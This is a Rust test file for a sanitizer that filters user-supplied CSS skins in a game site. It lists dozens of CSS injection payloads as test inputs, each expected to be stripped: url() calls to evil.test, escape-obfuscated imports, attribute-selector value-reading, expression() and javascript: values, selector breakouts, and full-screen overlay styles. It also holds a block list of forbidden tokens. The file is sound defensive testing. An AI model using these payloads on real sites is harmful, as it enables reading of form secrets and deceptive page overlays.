use super::*;

fn css(source: &str) -> String {
    let css = clean(source).css;
    let rules = css.strip_prefix(FRAME).unwrap_or(&css).to_string();
    // Whatever comes in, these never come out.
    let lower = rules.to_ascii_lowercase();
    for word in [
        "url",
        "@",
        "\\",
        "<",
        "[",
        "\"",
        "'",
        "var(",
        "attr(",
        "--",
        "import",
        "expression",
        "position",
        "content",
        "/*",
        "fixed",
        ":root",
        "html",
        "body",
    ] {
        assert!(!lower.contains(word), "{word} in {rules} from {source}");
    }
    // Every rule begins in the game area.
    for rule in rules.lines() {
        let (selectors, _) = rule.split_once('{').unwrap();
        for selector in selectors.split(',') {
            assert!(selector.starts_with(".game-skin.game-skin "), "{selector}");
        }
    }
    rules
}

#[test]
fn looks_pass_and_stay_in_the_game_area() {
    assert_eq!(
        css(".panel, h2.title > span { color: #F0A; background: linear-gradient(45deg, red 10%, rgb(0 0 0 / 50%)); padding: 4px 1.5rem }"),
        ".game-skin.game-skin .panel,.game-skin.game-skin h2.title>span{color:#f0a;background:linear-gradient(45deg , red 10% , rgb(0 0 0 / 50%));padding:4px 1.5rem;}\n"
    );
    assert_eq!(
        css("tr:nth-child( EVEN ):hover td{text-shadow:0 0 8px gold}"),
        ".game-skin.game-skin tr:nth-child(even):hover td{text-shadow:0 0 8px gold;}\n"
    );
    let result = clean(".panel{color:red}");
    assert!(result.removed.is_empty());
    assert!(result.css.starts_with(".game-skin{overflow:clip"));
}

/// Each of these must leave nothing at all behind.
#[test]
fn attacks_leave_nothing() {
    for source in [
        // Requests to somebody else.
        ".panel{background:url(https://evil.test/a)}",
        ".panel{background:url('https://evil.test/a')}",
        ".panel{background:URL(//evil.test/a)}",
        ".panel{background:\\75rl(https://evil.test/a)}",
        ".panel{background:u\\72l(\"https://evil.test/a\")}",
        ".panel{background:\\000075\\000072\\00006c(https://evil.test/a)}",
        ".panel{background:u/**/rl(https://evil.test/a)}",
        ".panel{background-image:image-set('https://evil.test/a' 1x)}",
        ".panel{background-image:-webkit-image-set(url(https://evil.test/a) 1x)}",
        ".panel{background:image(https://evil.test)}",
        ".panel{background:cross-fade(url(a),url(b))}",
        ".panel{background:element(#password)}",
        ".panel{background:src('https://evil.test/a')}",
        ".panel{background:linear-gradient(red,url(https://evil.test))}",
        ".panel{list-style-image:url(https://evil.test/a)}",
        ".panel{border-image:url(https://evil.test/a) 1}",
        ".panel{cursor:url(https://evil.test/a),auto}",
        ".panel{filter:url(https://evil.test/a#b)}",
        ".panel{mask:url(https://evil.test/a)}",
        ".panel{behavior:url(a.htc)}",
        ".panel{-moz-binding:url(a.xml#b)}",
        ".panel{width:expression(alert(1))}",
        ".panel{background:javascript:alert(1)}",
        "@import 'https://evil.test/a.css';",
        "@import url(https://evil.test/a.css);",
        "@\\69mport 'https://evil.test/a.css';",
        "@IMPORT 'a.css';",
        "@charset 'utf-7';",
        "@namespace svg url(https://evil.test);",
        "@font-face{font-family:x;src:url(https://evil.test/a);unicode-range:U+0041}",
        "@media all{.panel{color:red}}",
        "@supports (color:red){.panel{color:red}}",
        "@layer a{.panel{color:red}}",
        "@scope (html){.panel{color:red}}",
        "@property --x{syntax:'<color>';inherits:true;initial-value:red}",
        "@keyframes a{from{color:red}}",
        "@container a{.panel{color:red}}",
        "@page{margin:0}",
        // Reading the page through attributes.
        "input[value^='a']{background:url(https://evil.test/a)}",
        "input[value^=a]{color:red}",
        "[name=csrf]{color:red}",
        "a[href*='token']{color:red}",
        "input\\5bvalue^=a\\5d{color:red}",
        ".panel:has(input){color:red}",
        ":is([value^=a]){color:red}",
        ".panel:not([value]){color:red}",
        ":where(html){color:red}",
        "a:visited{color:red}",
        "input:valid{color:red}",
        "input:autofill{color:red}",
        ".panel{content:attr(value)}",
        ".panel::before{content:'Enter your password'}",
        ".panel::before{color:red}",
        ".panel:before{color:red}",
        ".panel::selection{color:red}",
        // Leaving the game area.
        "html{color:red}",
        "body{color:red}",
        ":root{color:red}",
        ":host{color:red}",
        "#content{color:red}",
        "body.app .panel{color:red}",
        "main{color:red}",
        "dialog{color:red}",
        "& .panel{color:red}",
        "> .panel{color:red}",
        "~ .panel{color:red}",
        ".panel >{color:red}",
        ".panel > > p{color:red}",
        ".panel,{color:red}",
        ",.panel{color:red}",
        ".panel||p{color:red}",
        "svg|a{color:red}",
        ".a}html{color:red}",
        ".pan\\65l\\{x{color:red}",
        ".\\3c script{color:red}",
        "{color:red}",
        "<style>{color:red}",
        // Covering, moving, hiding.
        ".panel{position:fixed}",
        ".panel{position:absolute;inset:0;z-index:9999}",
        ".panel{p\\6fsition:fixed}",
        ".panel{POSITION:FIXED}",
        ".panel{position:sticky}",
        ".panel{transform:translate(-100vw)}",
        ".panel{translate:-100px}",
        ".panel{margin:-500px}",
        ".panel{margin:-1rem 0}",
        ".panel{margin:9999px}",
        ".panel{padding:1e9px}",
        ".panel{margin:calc(0px - 100px)}",
        ".panel{margin:min(-1px,0px)}",
        ".panel{width:100vw;height:100vh}",
        ".panel{display:none}",
        ".panel{visibility:hidden}",
        ".panel{opacity:0}",
        ".panel{opacity:.1}",
        ".panel{pointer-events:none}",
        ".panel{float:left}",
        ".panel{clip-path:inset(50%)}",
        ".panel{overflow:visible}",
        ".panel{isolation:auto}",
        ".panel{all:unset}",
        ".panel{zoom:9}",
        ".panel{outline:none}",
        ".panel{font-size:2em}",
        ".panel{font-size:900px}",
        ".panel{font-size:200%}",
        ".panel{box-shadow:0 0 0 9999px red}",
        ".panel{box-shadow:0 0 0 100vmax red}",
        ".panel{animation:a 1s infinite}",
        ".panel{transition:color 9s}",
        ".panel{background-attachment:fixed}",
        ".panel{background:red fixed}",
        ".panel{color:red !important}",
        ".panel{color:red ! important}",
        // Values by another way.
        ".panel{--x:red}",
        ".panel{--x:url(https://evil.test)}",
        ".panel{color:var(--x)}",
        ".panel{color:var(--x,url(https://evil.test))}",
        ".panel{color:env(x)}",
        ".panel{color:inherit}",
        ".panel{background:var(--sun)}",
        ".panel{color:#12}",
        ".panel{color:#ggg}",
        ".panel{color:'red'}",
        ".panel{font-family:'Evil'}",
        ".panel{font-family:Evil}",
        ".panel{color:rgb(var(--x))}",
        ".panel{color:rgb(1,2,calc(3))}",
        ".panel{color:color-mix(in srgb,red,url(a))}",
        ".panel{color:}",
        ".panel{color}",
        ".panel{color:{}}",
        ".panel{color:red;",
        // Rules in rules.
        ".panel{html &{color:red}}",
        ".panel{&:hover{color:red}}",
        ".panel{:root{color:red}}",
        ".panel{@media all{color:red}}",
    ] {
        // An unfinished rule is complete for a browser too.
        if source == ".panel{color:red;" {
            assert_eq!(css(source).matches("color:red").count(), 1);
            continue;
        }
        let rules = css(source);
        assert!(rules.is_empty(), "{source} left {rules}");
        if source != "@charset 'utf-7';" {
            assert!(
                !clean(source).removed.is_empty(),
                "{source} is not reported"
            );
        }
    }
}

/// What is wrong goes, what is around it stays.
#[test]
fn the_rest_of_a_rule_and_of_the_text_stays() {
    let source = "@import 'x';\n.panel{color:red;position:fixed;background:url(x);border:1px solid blue}\nhtml{color:red}\np{color:lime}";
    assert_eq!(
        css(source),
        ".game-skin.game-skin .panel{color:red;border:1px solid blue;}\n.game-skin.game-skin p{color:lime;}\n"
    );
    let removed: Vec<_> = clean(source)
        .removed
        .into_iter()
        .map(|removed| (removed.line, removed.reason, removed.what))
        .collect();
    assert_eq!(
        removed,
        [
            (1, Reason::AtRule, "@import 'x'".to_string()),
            (2, Reason::Property, "position:fixed".to_string()),
            (2, Reason::Value, "background:url(x)".to_string()),
            (3, Reason::Selector, "html".to_string()),
        ]
    );
}

/// Comments, strings and brackets that try to hide where a rule ends.
#[test]
fn unbalanced_text_opens_no_other_rule() {
    for source in [
        ".panel{color:red}/*",
        ".panel{color:red}*/html{color:red}",
        ".panel{color:'}html{color:red}'}",
        ".panel{color:(}html{color:red}",
        ".panel{background:url(}html{color:red}",
        ".panel{color:\"\n}html{color:red}",
        "<!-- html{color:red} -->",
        ".panel{color:red}}html{color:red}",
        "\u{0}html{color:red}",
        "\u{feff}html{color:red}",
        ".panel{color:red\\}html{position:fixed}",
    ] {
        css(source);
    }
}

#[test]
fn what_is_too_much_is_cut_off() {
    let long = " ".repeat(MAX_BYTES + 1);
    assert_eq!(clean(&long).removed[0].reason, Reason::TooMuch);
    let many = "p{color:red}".repeat(MAX_RULES + 5);
    assert_eq!(css(&many).lines().count(), MAX_RULES);
    let list = vec!["p"; MAX_SELECTORS + 1].join(",");
    assert_eq!(css(&format!("{list}{{color:red}}")), "");
    assert_eq!(css("p p p p p p{color:red}"), "");
    // Deep brackets must not use up the stack.
    for open in ["(", "[", "{", "rgb(", "linear-gradient("] {
        css(&format!(
            "p{{color:{}",
            open.repeat(MAX_BYTES / open.len() - 4)
        ));
        css(&open.repeat(MAX_BYTES / open.len()));
        css(&format!("p{{background:{}", open.repeat(2000)));
    }
}

/// A result read again is the same: nothing in it means something new.
#[test]
fn numbers_and_colours_are_written_plainly() {
    assert_eq!(
        css("p{margin:0;letter-spacing:+1.50px;opacity:.5;line-height:1.5;border-radius:50%}"),
        ".game-skin.game-skin p{margin:0;letter-spacing:1.5px;opacity:0.5;line-height:1.5;border-radius:50%;}\n"
    );
    assert_eq!(css("p{opacity:1e-9}"), "");
    assert_eq!(
        css("p{color:hsl(200deg 50% 50% / .5)}"),
        ".game-skin.game-skin p{color:hsl(200deg 50% 50% / 0.5);}\n"
    );
}

#[test]
fn the_downloadable_player_template_passes_the_live_filter() {
    let source = include_str!("../../../app-web-frontend/src/client/account/look.js");
    let template = source
        .split_once("const themeTemplate = `")
        .unwrap()
        .1
        .split_once("`;")
        .unwrap()
        .0;
    let result = clean(template);
    assert!(result.removed.is_empty(), "{:?}", result.removed);
    assert!(result.css.contains(".queue-time"));
}
